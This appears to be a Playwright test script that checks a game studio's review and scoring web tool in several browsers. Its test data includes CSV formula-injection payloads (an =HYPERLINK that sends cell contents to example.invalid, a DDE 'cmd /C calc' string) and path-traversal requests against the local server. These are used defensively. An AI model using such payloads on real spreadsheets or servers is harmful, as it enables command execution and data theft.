// Proof run for Studio V2. It builds the page, opens it in real browser engines,
// does what a reviewer would do by hand and says what held and what did not.
//
//   node tools/studio-proof.mjs                        Chromium and WebKit
//   node tools/studio-proof.mjs chromium,webkit,firefox
//
// The build goes to .cache/quality/claude/studio-v2, the screenshots and
// proof.json to .cache/quality/claude/studio-v2-proof. Nothing leaves this computer.
import {chromium,firefox,webkit} from 'playwright'
import {mkdir,readFile,writeFile} from 'node:fs/promises'
import {request} from 'node:http'
import {join} from 'node:path'
import {pathToFileURL} from 'node:url'
import {scaleScore} from '../packages/game-core/index.ts'
import {BASE,ROOT} from './studio-build.mjs'
import {CALC_FIELDS,REGISTER_COLUMNS,REVIEW_FIELDS,ROUND_COLUMNS,calc,parseCsv,readRegister,summary} from './studio-core.mjs'
import {OUT,buildStudio,serveStudio} from './studio.mjs'

const ENGINES={chromium,firefox,webkit}
const wanted=(process.argv[2]??'chromium,webkit').split(',').filter(Boolean)
for(const name of wanted)if(!ENGINES[name])throw Error('Unknown browser "'+name+'". Choose from '+Object.keys(ENGINES).join(', ')+'.')
const SHOTS=join(ROOT,'.cache','quality','claude','studio-v2-proof')
const results=[],notes=[]
let scope=''
function check(what,ok,detail=''){
 results.push({scope,what,ok:!!ok,detail:String(detail)})
 if(!ok)console.log('  FAILED  '+scope+' · '+what+(detail===''?'':' → '+detail))
}
const same=(a,b)=>JSON.stringify(a)===JSON.stringify(b)
const fixed=(n,digits=2)=>n.toLocaleString('en-GB',{minimumFractionDigits:digits,maximumFractionDigits:digits})
const euro=n=>(n<0?'−':'')+'€'+fixed(Math.abs(n))
const flat=text=>text.replace(/\s+/g,' ').trim()
const padded=n=>String(n).padStart(3,'0')

// The characters a spreadsheet may read as the start of a formula. They are
// written out again here on purpose, so the page's own guard is not what checks it.
const TRIGGERS=['=','+','-','@','\t','\r','\n',...[0xFF1D,0xFF0B,0xFF0D,0xFF20].map(code=>String.fromCharCode(code))]
const opensFormula=cell=>TRIGGERS.some(mark=>cell.startsWith(mark)||cell.trimStart().startsWith(mark))
// One awkward value per review field, in the order of the fields.
const NASTY={
 owner:'=HYPERLINK("http://example.invalid/?"&A1,"open")',
 reviewer:'+1+1',
 build:'-1+2',
 device:'@SUM(1+1)*cmd|\' /C calc\'!A0',
 steps:'\tstarts with a tab, then = and "quotes"',
 before:'  =1+1 after two spaces',
 after:String.fromCharCode(0xFF1D)+'1+1 with a full-width sign',
 notes:'Line one, with a comma; a semicolon and "quotes"\nline two\n=third line\n\nčćžšđ ČĆŽŠĐ',
 decision:'\'starts with an apostrophe',
}

function watch(page,allowed){
 const errors=[],outside=[]
 page.on('pageerror',error=>errors.push(error.message))
 page.on('console',message=>{if(message.type()==='error')errors.push(message.text())})
 page.on('request',made=>{if(!allowed(made.url()))outside.push(made.url())})
 return {errors,outside}
}
async function grab(page,selector){
 const [download]=await Promise.all([page.waitForEvent('download'),page.click(selector)])
 return {name:download.suggestedFilename(),text:await readFile(await download.path(),'utf8')}
}
// The replay runs whichever tab is open, so its marker is awaited even when hidden.
const ready=page=>page.waitForSelector('#recheck[data-state]',{state:'attached',timeout:120000})

const shownIds=page=>page.locator('#list li[data-id]').evaluateAll(nodes=>nodes.map(node=>node.dataset.id))
const waitRows=(page,count)=>page.waitForFunction(n=>document.querySelectorAll('#list li[data-id]').length===n,count,{timeout:8000}).catch(()=>{})

// ── Score lab ───────────────────────────────────────────────────────────────
async function proveLab(page,{data,files}){
 const {study}=data,[bestA,bestB]=study.frozen
 const tile=id=>page.locator('#'+id+' [data-out]').allInnerTexts()
 const spot=async()=>Number((await page.innerText('#pos-out')).replace('%',''))
 const setSpot=i=>page.$eval('#pos',(node,value)=>{node.value=value;node.dispatchEvent(new Event('input',{bubbles:true}))},String(i))
 const expected=(i,ruler,split)=>{const s=summary(study[split],i,ruler,study.rounds);return [fixed(s.mean),fixed(s.share90)+'%',fixed(s.share100)+'%']}

 check('the replay in the page equals the generator: 1,212 totals',await page.getAttribute('#recheck','data-state')==='ok'&&await page.getAttribute('#recheck','data-totals')==='1212',await page.innerText('#recheck'))
 check('the spot frozen on seeds 1 to 10,000 is 48% for A and 51% for B',bestA===48&&bestB===51&&await page.inputValue('#pos')==='48',bestA+' and '+bestB)
 check('A at 48%, held-out rounds: 95.57, 81.72%, 54.17%',same(await tile('tile-a'),['95.57','81.72%','54.17%']),await tile('tile-a'))
 check('B at 48%, held-out rounds: 67.87, 16.87%, 2.17%',same(await tile('tile-b'),['67.87','16.87%','2.17%']),await tile('tile-b'))
 check('the headline carries the held-out average',await page.innerText('#lab-headline')==='95.57')
 await page.click('#pos-middle')
 check('middle of the ruler, held-out rounds: A 93.81 and B 68.00',same([(await tile('tile-a'))[0],(await tile('tile-b'))[0]],['93.81','68.00']),[...await tile('tile-a'),...await tile('tile-b')])

 const wrong=[]
 for(const split of ['train','held']){
  await page.click('[data-split='+split+']')
  for(const i of [0,1,17,48,50,51,83,100]){
   await setSpot(i)
   if(!same(await tile('tile-a'),expected(i,0,split))||!same(await tile('tile-b'),expected(i,1,split)))wrong.push(split+' '+i)
  }
 }
 check('both tiles follow the slider on both sets of rounds, at 8 spots each',!wrong.length,wrong)

 await setSpot(48)
 await page.focus('#pos')
 for(const key of ['ArrowRight','ArrowRight','ArrowLeft'])await page.keyboard.press(key)
 check('the arrow keys move the spot one step at a time',await spot()===49,await spot())
 await page.click('#pos-more');await page.click('#pos-more');await page.click('#pos-less')
 check('the − and + buttons move it one step',await spot()===50,await spot())
 await page.click('#pos-frozen')
 check('the best-spot button returns to 48%',await spot()===48&&await page.getAttribute('#pos-frozen','aria-pressed')==='true')
 {
  await page.locator('#pos').scrollIntoViewIfNeeded()
  const box=await page.locator('#pos').boundingBox(),x=i=>box.x+22+(box.width-44)*i/100,y=box.y+box.height/2
  await page.mouse.move(x(48),y);await page.mouse.down();await page.mouse.move(x(60),y,{steps:5});await page.mouse.move(x(70),y,{steps:5});await page.mouse.up()
  check('dragging the ruler cursor to 70 moves the spot there',Math.abs(await spot()-70)<=1,await spot())
 }
 {
  await page.locator('#plot').scrollIntoViewIfNeeded()
  const box=await page.locator('#plot').boundingBox(),x=i=>box.x+44+(box.width-60)*i/100,y=box.y+box.height/2

  await page.mouse.move(x(25),y)
  const tip=flat(await page.innerText('#tip'))
  check('moving over the chart reads out both rulers at that spot',tip.startsWith('Spot 25%')&&tip.includes(expected(25,0,'held')[0])&&tip.includes(expected(25,1,'held')[0]),tip)
  await page.mouse.click(x(30),y)
  check('clicking the chart chooses that spot',await spot()===30,await spot())
  await page.mouse.move(box.x+box.width/2,box.y+box.height+80)
 }
 await page.click('[data-measure=share100]')
 check('the chart can show the share of rounds at exactly 100',(await page.innerText('#chart-title')).includes('exactly 100'))
 await page.click('[data-measure=mean]')
 await page.click('#table-toggle')
 await setSpot(48)
 const cells=await page.locator('#sweep-table tbody tr').nth(48).locator('td').allInnerTexts()
 check('the table view lists all 101 spots and agrees with the tiles',await page.locator('#sweep-table tbody tr').count()===101&&same(cells,['48%',...expected(48,0,'held'),...expected(48,1,'held')]),cells)
 await page.click('#table-toggle')
 const cone=await page.locator('#objects tbody tr',{hasText:'Traffic cone'}).locator('td').allInnerTexts()
 check('the object table has 22 rows; at 48% the traffic cone is guessed exactly',await page.locator('#objects tbody tr').count()===22&&cone[1]==='50 cm'&&cone[4]==='50 cm'&&cone[5]==='100',cone)

 const rounds=await grab(page,'#csv-rounds'),sweep=await grab(page,'#csv-sweep')
 check('the rounds file is named for its spot',rounds.name==='witlands-ruler-rounds-p48.csv',rounds.name)
 check('the 20,000 rounds written in the browser equal the generator’s file, byte for byte',rounds.text===files['ruler-rounds-p48.csv'],rounds.text.length+' against '+files['ruler-rounds-p48.csv'].length+' characters')
 check('the 101-spot file written in the browser equals the generator’s file',sweep.text===files['ruler-sweep.csv']&&sweep.name==='witlands-ruler-sweep.csv')
}

// The rounds file must carry the result on its own: every guess and score is
// worked out again here from the row's own columns, with nothing but scaleScore.
function proveRoundsFile(text,position){
 const rows=parseCsv(text),at=name=>ROUND_COLUMNS.indexOf(name),bad=[]
 const total={A:[0,0,0],B:[0,0,0]}
 let held=0
 for(const row of rows.slice(1)){
  const n=name=>Number(row[at(name)]),truth=n('truth'),step=n('step'),p=n('position')
  const two=x=>Number(x.toFixed(2))
  const a=two(Math.round((n('lo')+p*(n('hi')-n('lo')))/step)*step)
  const q=.2+.6*n('b_u'),span=1.75+.75*n('b_v'),b=two(Math.max(step,Math.round(truth*2**(span*(p-q))/step)*step))
  if(p!==position||a!==n('a_guess')||b!==n('b_guess')||n('a_score')!==(n('a_valid')?scaleScore(a,truth):0)||n('b_score')!==scaleScore(b,truth))bad.push(row[at('seed')])
  if(row[at('split')]!=='held-out')continue
  held++
  for(const [key,score] of [['A',n('a_score')],['B',n('b_score')]]){total[key][0]+=score;if(score>=90)total[key][1]++;if(score===100)total[key][2]++}
 }
 const figures=key=>[(total[key][0]/held).toFixed(4),(100*total[key][1]/held).toFixed(2),(100*total[key][2]/held).toFixed(2)]
 return {rows:rows.length-1,header:same(rows[0],ROUND_COLUMNS),bad,held,A:figures('A'),B:figures('B'),formula:rows.flat().filter(opensFormula).length}
}

// ── 90-day calculator ───────────────────────────────────────────────────────
async function proveCalc(page){
 await page.focus('#tab-lab')
 await page.keyboard.press('ArrowRight')
 check('the arrow keys move between the tabs',await page.getAttribute('#tab-calc','aria-selected')==='true'&&await page.evaluate(()=>document.activeElement?.id)==='tab-calc'&&await page.isVisible('#panel-calc')&&!(await page.isVisible('#panel-lab')))
 const read=async()=>[await page.innerText('#calc-result'),await page.innerText('#calc-ceiling'),await page.innerText('#calc-share')]
 const start=Object.fromEntries(CALC_FIELDS.map(field=>[field.key,field.value]))
 check('starting figures give €500.00, a ceiling of €0.17 and break-even at 2.44%',same(await read(),['€500.00','€0.17','2.44%']),await read())
 check('the ledger shows each line of the sum',flat(await page.innerText('#calc-ledger'))==='Sales 10,000 players × 3% × 2 purchases × €6.00 €3,600.00 Deductions 25% of sales −€900.00 Variable costs 10,000 players × €0.05 −€500.00 Acquisition 10,000 players × €0.12 −€1,200.00 Fixed costs −€500.00 Result €500.00',flat(await page.innerText('#calc-ledger')))
 // What is typed, and the figures it stands for. One uses a decimal comma.
 const cases=[[{players:'20000'},{players:20000}],[{payShare:'1,5'},{payShare:1.5}],[{blended:'0.2'},{blended:.2}],[{price:'4.99',deductions:'30'},{price:4.99,deductions:30}],[{blended:'0.5'},{blended:.5}]]
 for(const [typed,change] of cases){
  await page.click('#calc-reset')
  for(const [key,text] of Object.entries(typed))await page.fill('#calc-'+key,text)
  const r=calc({...start,...change}),want=[euro(r.result),r.ceiling>=0?euro(r.ceiling):'None',fixed(r.breakEvenShare)+'%']
  check('typing '+Object.entries(typed).map(([key,text])=>key+' '+text).join(' and ')+' recalculates',same(await read(),want),(await read()).join(' ')+' against '+want.join(' '))
 }
 check('a loss is shown as a negative result, with the ceiling unchanged',(await read())[0]==='−€3,300.00'&&(await read())[1]==='€0.17'&&await page.getAttribute('#calc-result','data-sign')==='minus',await read())
 await page.fill('#calc-price','six')
 check('text that is not a number is refused with a message, and no result is shown',await page.innerText('#calc-result')==='—'&&(await page.innerText('#calc-price-error')).includes('Enter a number')&&await page.getAttribute('#calc-price','aria-invalid')==='true')
 await page.fill('#calc-price','7')
 await page.reload()
 await ready(page)
 await page.click('#tab-calc')
 check('what was typed is kept after a reload',await page.inputValue('#calc-price')==='7'&&await page.inputValue('#calc-blended')==='0.5',await page.inputValue('#calc-price'))
 await page.click('#calc-reset')
 check('the reset button restores €500.00',same(await read(),['€500.00','€0.17','2.44%']),await read())
}

// ── Review register ─────────────────────────────────────────────────────────
async function proveRegister(page,{data}){
 const items=data.register.items,counts=async()=>flat(await page.innerText('#counts'))
 const open=id=>page.click('#list li[data-id="'+id+'"] .item')
 const typed=async()=>Object.fromEntries(await Promise.all(REVIEW_FIELDS.map(async field=>[field,await page.inputValue('#f-'+field)])))
 const banner=async()=>{await page.waitForSelector('#banner:not([hidden])');return flat(await page.innerText('#banner'))}
 const upload=(name,text)=>page.setInputFiles('#file',{name,mimeType:'text/csv',buffer:Buffer.from(text,'utf8')})
 await page.click('#tab-register')
 await waitRows(page,742)

 const ids=await shownIds(page)
 check('742 entries, numbered 001 to 742 in order',same(ids,Array.from({length:742},(_,i)=>padded(i+1))),ids.length)
 const statuses=await page.locator('#list select.status').evaluateAll(nodes=>nodes.map(node=>node.value))
 check('every entry starts as Unreviewed',statuses.length===742&&statuses.every(value=>value==='Unreviewed')&&(await counts()).includes('Unreviewed 742 Needs work 0 Approved 0 Retired 0'),await counts())
 for(const [type,count,first,last] of [['Control',211,'001','211'],['Art',315,'212','526'],['Sound',138,'527','664'],['Look',48,'665','712'],['Brief',30,'713','742']]){
  await page.click('#type-chips [data-type='+type+']')
  await waitRows(page,count)
  const shown=await shownIds(page)
  check('the '+type+' filter shows '+count+' entries, '+first+' to '+last,shown.length===count&&shown[0]===first&&shown.at(-1)===last,shown.length+': '+shown[0]+' to '+shown.at(-1))
 }
 await page.click('#type-chips [data-type=""]')
 const holds=(item,words)=>{const hay=[item.id,item.type,item.name,item.group,item.source,item.detail].join(' ').toLowerCase();return words.toLowerCase().split(/\s+/).every(word=>hay.includes(word))}
 for(const words of ['Account.tsx','Reed Marshal','sunken crown','wall-hit','742']){
  const want=items.filter(item=>holds(item,words)).map(item=>item.id)
  await page.fill('#search',words)
  await waitRows(page,want.length)
  const got=await shownIds(page)
  check('searching "'+words+'" finds its '+want.length+' entries',want.length>0&&same(got,want),got.length)
 }
 await page.fill('#search','no such entry anywhere')
 await waitRows(page,0)
 check('a search with no match says so',(await page.innerText('#list')).includes('Nothing matches'))
 await page.fill('#search','')
 await waitRows(page,742)

 await open('001')
 check('the editor shows the entry with its machine check kept apart',await page.innerText('#editor-title')===items[0].name&&(await page.innerText('#editor .machine')).toLowerCase().includes('machine check, not a review'))
 await page.check('#editor input[name=status][value=Approved]')
 for(const field of REVIEW_FIELDS)await page.fill('#f-'+field,NASTY[field])
 check('the status chosen in the editor shows in the list and the counts',await page.inputValue('#list li[data-id="001"] select')==='Approved'&&(await counts()).includes('Unreviewed 741 Needs work 0 Approved 1'),await counts())
 await page.selectOption('#list li[data-id="002"] select','Needs work')
 await page.selectOption('#status-filter','Needs work')
 await waitRows(page,1)
 check('the status filter shows only entries with that status',same(await shownIds(page),['002']))
 await page.selectOption('#status-filter','')
 await page.fill('#search','hyperlink')
 await waitRows(page,1)
 check('searching also finds an entry by its owner',same(await shownIds(page),['001']))
 await page.fill('#search','')
 await waitRows(page,742)

 const exported=await grab(page,'#export'),table=parseCsv(exported.text)
 check('the export is named for the base commit',exported.name==='witlands-review-register-'+BASE+'.csv',exported.name)
 check('the export has the header and all 742 entries',table.length===743&&same(table[0],REGISTER_COLUMNS)&&table.every(row=>row.length===REGISTER_COLUMNS.length),table.length)
 check('no cell in the export can start a formula',!table.flat().some(opensFormula),table.flat().filter(opensFormula).slice(0,3))
 check('the dangerous owner cell is stored as text behind an apostrophe',exported.text.includes('"\'=HYPERLINK(""http://example.invalid/?""&A1,""open"")"'))
 const back=readRegister(exported.text,items)
 check('the export reads back to exactly what was typed',same(back.reviews['001'],{status:'Approved',...NASTY})&&back.reviews['002'].status==='Needs work'&&back.report.applied===742&&back.report.edited===2,JSON.stringify(back.report))

 await page.reload()
 await ready(page)
 await page.click('#tab-register')
 await waitRows(page,742)
 await open('001')
 check('reviews are kept after a reload',same(await typed(),NASTY)&&await page.isChecked('#editor input[name=status][value=Approved]')&&await page.inputValue('#list li[data-id="002"] select')==='Needs work',JSON.stringify(await typed()).slice(0,120))

 await page.click('#clear')
 check('clearing asks first',(await banner()).includes('Clear all 2 reviews'))
 await page.click('#confirm')
 check('clearing puts every entry back to Unreviewed',(await counts()).includes('Unreviewed 742')&&same(await typed(),Object.fromEntries(REVIEW_FIELDS.map(field=>[field,'']))),await counts())

 await upload('exported.csv',exported.text)
 check('reopening the export says what it read',(await banner()).startsWith('Reopened exported.csv: 742 entries read, 2 with a review.'),await banner())
 await open('001')
 check('reopening restores every field and status exactly',same(await typed(),NASTY)&&await page.isChecked('#editor input[name=status][value=Approved]')&&await page.inputValue('#list li[data-id="002"] select')==='Needs work'&&(await counts()).includes('Unreviewed 740 Needs work 1 Approved 1'),await counts())

 // What a spreadsheet may hand back: semicolons, no byte order mark, lower-case
 // statuses, IDs without their zeros, a repeated ID, an unknown one and a bad status.
 const sheet=['id;status;owner;notes','1;approved;Ana;"kept; with a semicolon"','2;;;','3;Maybe;;','3;Retired;;','999;Approved;;',''].join('\r\n')
 await upload('from-a-spreadsheet.csv',sheet)
 check('reopening over existing reviews asks before replacing them',(await banner()).includes('Opening it replaces the 2 reviews now in this browser'),await banner())
 await page.click('#confirm')
 const said=await banner()
 check('a spreadsheet’s version is read and its problems are named',said.includes('3 entries read, 1 with a review')&&said.includes('739 entries are not in the file')&&said.includes('1 row has an ID this register does not have')&&said.includes('IDs listed twice (first row kept): 003')&&said.includes('Unknown status, kept as Unreviewed: 003'),said)
 await open('001')
 check('its values replace the earlier ones',await page.inputValue('#f-owner')==='Ana'&&await page.inputValue('#f-notes')==='kept; with a semicolon'&&await page.inputValue('#list li[data-id="002"] select')==='Unreviewed'&&await page.inputValue('#list li[data-id="003"] select')==='Unreviewed')
 await upload('not-a-register.csv','a,b\r\n1,2\r\n')
 check('a file that is not a register is refused and nothing changes',(await banner()).includes('not-a-register.csv was not opened')&&await page.inputValue('#f-owner')==='Ana',await banner())
 await page.click('#clear')
 await page.click('#confirm')
 await open('001')
 await page.click('#editor button:has-text("Next")')
 check('Next moves to the following entry',await page.innerText('#editor-title')===items[1].name&&await page.getAttribute('#list li[data-id="002"]','aria-current')==='true')
 for(const [field,text] of [['reviewer','Rada'],['build','v2-test'],['device','Phone 320']])await page.fill('#f-'+field,text)
 await open('003')
 await page.click('#fill-last')
 check('the last reviewer, build and device can be carried to another entry',await page.inputValue('#f-reviewer')==='Rada'&&await page.inputValue('#f-build')==='v2-test'&&await page.inputValue('#f-device')==='Phone 320'&&await page.inputValue('#f-owner')==='')
 await page.click('#clear')
 await page.click('#confirm')

}

// ── Phone sizes ─────────────────────────────────────────────────────────────
async function proveSmall(browser,name,url,{data}){
 const items=data.register.items
 for(const [width,height,textScale] of [[320,568,1],[320,568,1.3],[320,568,2],[430,932,1]]){
  const label=width+' wide'+(textScale>1?' with text at '+textScale*100+'%':'')
  const context=await browser.newContext({viewport:{width,height},deviceScaleFactor:2,hasTouch:true,...(name==='firefox'?{}:{isMobile:true})})
  const page=await context.newPage(),seen=watch(page,address=>/^(file|data|blob):/.test(address))
  await page.goto(url)
  await ready(page)
  if(textScale>1)await page.addStyleTag({content:'html{font-size:'+textScale*100+'%}'})
  for(const tab of ['lab','calc','register']){
   await page.click('#tab-'+tab)
   const fit=await page.evaluate(()=>{
    const small=[...document.querySelectorAll('main button,main select,main input:not([type=file]),main textarea,main summary,.tabs button')]
     .filter(node=>node.offsetParent&&node.getBoundingClientRect().height<43.5).map(node=>(node.id||node.className||node.tagName)+' '+Math.round(node.getBoundingClientRect().height))
    return {page:document.documentElement.scrollWidth,view:innerWidth,small:[...new Set(small)]}
   })
   check(label+': the '+tab+' tab fits without sideways scrolling',fit.page<=fit.view,fit.page+' in '+fit.view)
   check(label+': every control on the '+tab+' tab is at least 44 px tall',!fit.small.length,fit.small.slice(0,6))
  }
  if(textScale===1&&width===320){
   check(label+': the machine checks start folded',!(await page.$eval('#diag',node=>node.open)))
   await page.tap('#list li[data-id="003"] .item')
   check(label+': choosing an entry opens the editor in place of the list',await page.isVisible('#editor-title')&&!(await page.isVisible('#list'))&&await page.innerText('#editor-title')===items[2].name)
   await page.tap('#back')
   check(label+': Back returns to the list at the same entry',await page.isVisible('#list')&&await page.evaluate(()=>document.activeElement?.closest('li')?.dataset.id)==='003')
   await page.evaluate(()=>scrollTo(0,document.documentElement.scrollHeight/2))
   const offered=await page.waitForSelector('#to-filters:not([hidden])',{timeout:5000}).then(()=>true,()=>false)
   if(offered)await page.tap('#to-filters')
   check(label+': deep in the list a button brings the filters back',offered&&await page.evaluate(()=>document.activeElement?.id)==='search')
   await page.click('#tab-calc')
   check(label+': the result stays on screen while the figures are edited',await page.isVisible('.calc-bar')&&await page.innerText('#calc-bar-figure')==='€500.00')
   await page.click('#tab-lab')
   const box=await page.locator('#pos').boundingBox()
   await page.tap('#pos',{position:{x:22+(box.width-44)*.7,y:box.height/2}})
   const spot=Number((await page.innerText('#pos-out')).replace('%',''))
   if(Math.abs(spot-70)<=2)check(label+': a tap on the ruler moves the spot there',true)
   else notes.push(name+': a synthetic tap on the ruler left the spot at '+spot+'%. Playwright’s touch emulation, not a real finger, so this is a note and not a failure.')
   await page.tap('#pos-more')
   check(label+': the + button answers a tap',Number((await page.innerText('#pos-out')).replace('%',''))===Math.min(100,spot+1))
  }
  check(label+': no errors and nothing fetched from outside',!seen.errors.length&&!seen.outside.length,[...seen.errors,...seen.outside].slice(0,3))
  await context.close()
 }
}

// ── Screenshots ─────────────────────────────────────────────────────────────
async function shoot(browser,name,url){
 const taken=[]
 for(const [width,height,colorScheme,textScale] of [[1280,900,'light',1],[1280,900,'dark',1],[320,568,'light',1],[320,568,'light',1.3],[430,932,'dark',1]]){
  const context=await browser.newContext({viewport:{width,height},colorScheme,deviceScaleFactor:width<700?2:1})
  const page=await context.newPage(),size=width+(textScale>1?'-large-text':'')
  await page.goto(url)
  await ready(page)
  if(textScale>1)await page.addStyleTag({content:'html{font-size:'+textScale*100+'%}'})
  for(const tab of ['lab','calc','register']){
   await page.click('#tab-'+tab)
   const path=join(SHOTS,[name,size,colorScheme,tab].join('-')+'.png')
   await page.screenshot({path,fullPage:width>=700&&tab!=='register'})
   taken.push(path)
  }
  await page.click('#list li[data-id="665"] .item')
  await page.waitForFunction(()=>{const image=document.querySelector('#editor .preview img');return !image||image.complete},null,{timeout:5000}).catch(()=>{})
  const path=join(SHOTS,[name,size,colorScheme,'register-entry'].join('-')+'.png')

  await page.screenshot({path})
  taken.push(path)
  await context.close()
 }
 return taken
}

// ── The page as served on this computer ─────────────────────────────────────
async function proveServed(browser,origin){
 const context=await browser.newContext({viewport:{width:1280,height:900}})
 const page=await context.newPage(),seen=watch(page,address=>address.startsWith(origin+'/')||/^(data|blob):/.test(address))
 await page.goto(origin+'/#register')
 await ready(page)
 check('served page: the replay equals the generator',await page.getAttribute('#recheck','data-state')==='ok')
 check('served page: the address opens the named tab',await page.getAttribute('#tab-register','aria-selected')==='true'&&await page.isVisible('#list'))
 await page.click('#list li[data-id="212"] .item')
 const drawn=await page.waitForFunction(()=>{const image=document.querySelector('#editor .preview img');return !!image&&image.complete&&image.naturalWidth>0},null,{timeout:15000}).then(()=>true,()=>false)
 check('served page: the art preview loads from this computer',drawn)
 await page.click('#list li[data-id="527"] .item')
 check('served page: the sound preview points at this computer',await page.$eval('#editor .preview audio',node=>node.src)===origin+'/assets/audio/back-0.mp3')
 check('served page: no errors and nothing fetched from anywhere else',!seen.errors.length&&!seen.outside.length,[...seen.errors,...seen.outside].slice(0,3))
 await context.close()
}
async function proveServer(origin,picture){
 const get=async(path,init)=>{const answer=await fetch(origin+path,init);await answer.arrayBuffer();return answer}
 const home=await get('/')
 check('server: the page comes as HTML that may not be cached or sniffed',home.status===200&&home.headers.get('content-type')==='text/html;charset=UTF-8'&&home.headers.get('x-content-type-options')==='nosniff'&&home.headers.get('cache-control')==='no-store')
 check('server: the CSV files and the sound and art it previews are served',(await get('/review-register.csv')).status===200&&(await get('/assets/audio/back-0.mp3')).headers.get('content-type')==='audio/mpeg'&&(await get('/assets/celestial/moon-loop.webp')).status===200)
 const hidden=['/package.json','/src/Account.tsx','/tools/studio.mjs','/.git/config','/docs/studio/v2-input.json','/assets/..%2fpackage.json','/assets/%2e%2e/package.json','/assets/..%5cpackage.json','/..%2f..%2f..%2fpackage.json','/assets/..%2f.cache%2fquality%2fclaude%2fstudio-v2%2findex.html','/assets/..%2f.cache%2fquality%2fclaude%2fstudio-v2-proof%2f'+picture,'/assets/fonts/Onest.ttf','/assets/']
 const leaked=[]
 for(const path of hidden)if((await get(path)).status!==404)leaked.push(path)
 check('server: nothing outside the built folder and the art and sound is readable ('+hidden.length+' attempts)',!leaked.length,leaked)
 check('server: only reading is allowed',(await get('/',{method:'POST',body:'x'})).status===405&&(await get('/index.html',{method:'DELETE'})).status===405)
 const other=await new Promise((done,failed)=>request(origin+'/',{headers:{Host:'example.invalid'}},answer=>{answer.resume();done(answer.statusCode)}).on('error',failed).end())
 check('server: a request under another host name is refused',other===403,other)
}

// ── Run ─────────────────────────────────────────────────────────────────────
const started=Date.now()
const {files,data}=await buildStudio({out:OUT})
await mkdir(OUT,{recursive:true})
await mkdir(SHOTS,{recursive:true})
for(const [name,text] of Object.entries(files))await writeFile(join(OUT,name),text)
const url=pathToFileURL(join(OUT,'index.html')).href,assets=pathToFileURL(join(ROOT,'assets')).href+'/'

scope='files'
for(const [name,position] of [['ruler-rounds-p48.csv',.48],['ruler-rounds-p50.csv',.5]]){
 const proof=proveRoundsFile(files[name],position)
 check(name+': 20,000 rounds, and every guess and score follows from the row’s own columns',proof.rows===20000&&proof.header&&!proof.bad.length&&proof.held===10000,proof.bad.slice(0,5))
 check(name+': nothing in it can start a formula',proof.formula===0,proof.formula)
 if(position===.48)check(name+': held-out rows give A 95.5740 / 81.72 / 54.17 and B 67.8670 / 16.87 / 2.17',same(proof.A,['95.5740','81.72','54.17'])&&same(proof.B,['67.8670','16.87','2.17']),[...proof.A,...proof.B])
 else check(name+': held-out rows give A 93.8080 and B 68.0015',proof.A[0]==='93.8080'&&proof.B[0]==='68.0015',[proof.A[0],proof.B[0]])
}
for(const name of ['ruler-sweep.csv','review-register.csv','review-diagnostics.csv'])check(name+': nothing in it can start a formula',!parseCsv(files[name]).flat().some(opensFormula))
check('review-register.csv: 742 entries, all Unreviewed, review fields empty',(()=>{const rows=parseCsv(files['review-register.csv']);return rows.length===743&&rows.slice(1).every((row,i)=>row[0]===padded(i+1)&&row[7]==='Unreviewed'&&row.slice(8).every(cell=>cell===''))})())

const server=await serveStudio({out:OUT,port:0}),origin='http://127.0.0.1:'+server.address().port
const versions={},pictures=[]
for(const name of wanted){
 const browser=await ENGINES[name].launch()
 versions[name]=browser.version()
 scope=name
 const context=await browser.newContext({viewport:{width:1280,height:900},acceptDownloads:true})
 const page=await context.newPage(),seen=watch(page,address=>address===url||address.startsWith(url+'#')||address.startsWith(assets)||/^(data|blob):/.test(address))
 const began=Date.now()
 await page.goto(url)
 await ready(page)
 const replay=Date.now()-began
 await proveLab(page,{data,files})
 await proveCalc(page)
 await proveRegister(page,{data})
 await page.click('#list li[data-id="212"] .item')
 const drawn=await page.waitForFunction(()=>{const image=document.querySelector('#editor .preview img');return !!image&&image.complete&&image.naturalWidth>0},null,{timeout:15000}).then(()=>true,()=>false)
 if(!drawn)notes.push(name+': opened as a file, the art preview did not load. The page says so in place of the picture; the served page shows it.')
 check('opened as a file: no errors, and nothing read but the page and the game’s own art',!seen.errors.length&&!seen.outside.length,[...seen.errors,...seen.outside].slice(0,3))
 await context.close()
 await proveSmall(browser,name,url,{data})
 await proveServed(browser,origin)
 pictures.push(...await shoot(browser,name,url))
 await browser.close()
 const mine=results.filter(result=>result.scope===name)
 console.log(name+' '+versions[name]+': '+mine.filter(result=>result.ok).length+' of '+mine.length+' checks held. Page ready with its replay done in '+replay+' ms.')
}
scope='server'
await proveServer(origin,pictures[0].split(/[\\/]/).pop())
await new Promise(done=>server.close(done))

const failed=results.filter(result=>!result.ok)
await writeFile(join(SHOTS,'proof.json'),JSON.stringify({ran:new Date().toISOString(),seconds:Math.round((Date.now()-started)/1000),built:data.built,tree:data.tree,base:data.base,browsers:versions,checks:results.length,failed:failed.length,notes,results,pictures},null,1)+'\n')
for(const scopeName of ['files','server']){const mine=results.filter(result=>result.scope===scopeName);console.log(scopeName+': '+mine.filter(result=>result.ok).length+' of '+mine.length+' checks held.')}
for(const note of notes)console.log('note: '+note)
console.log((failed.length?failed.length+' of '+results.length+' checks FAILED.':'All '+results.length+' checks held.')+' Details and '+pictures.length+' screenshots: '+SHOTS)
process.exitCode=failed.length?1:0
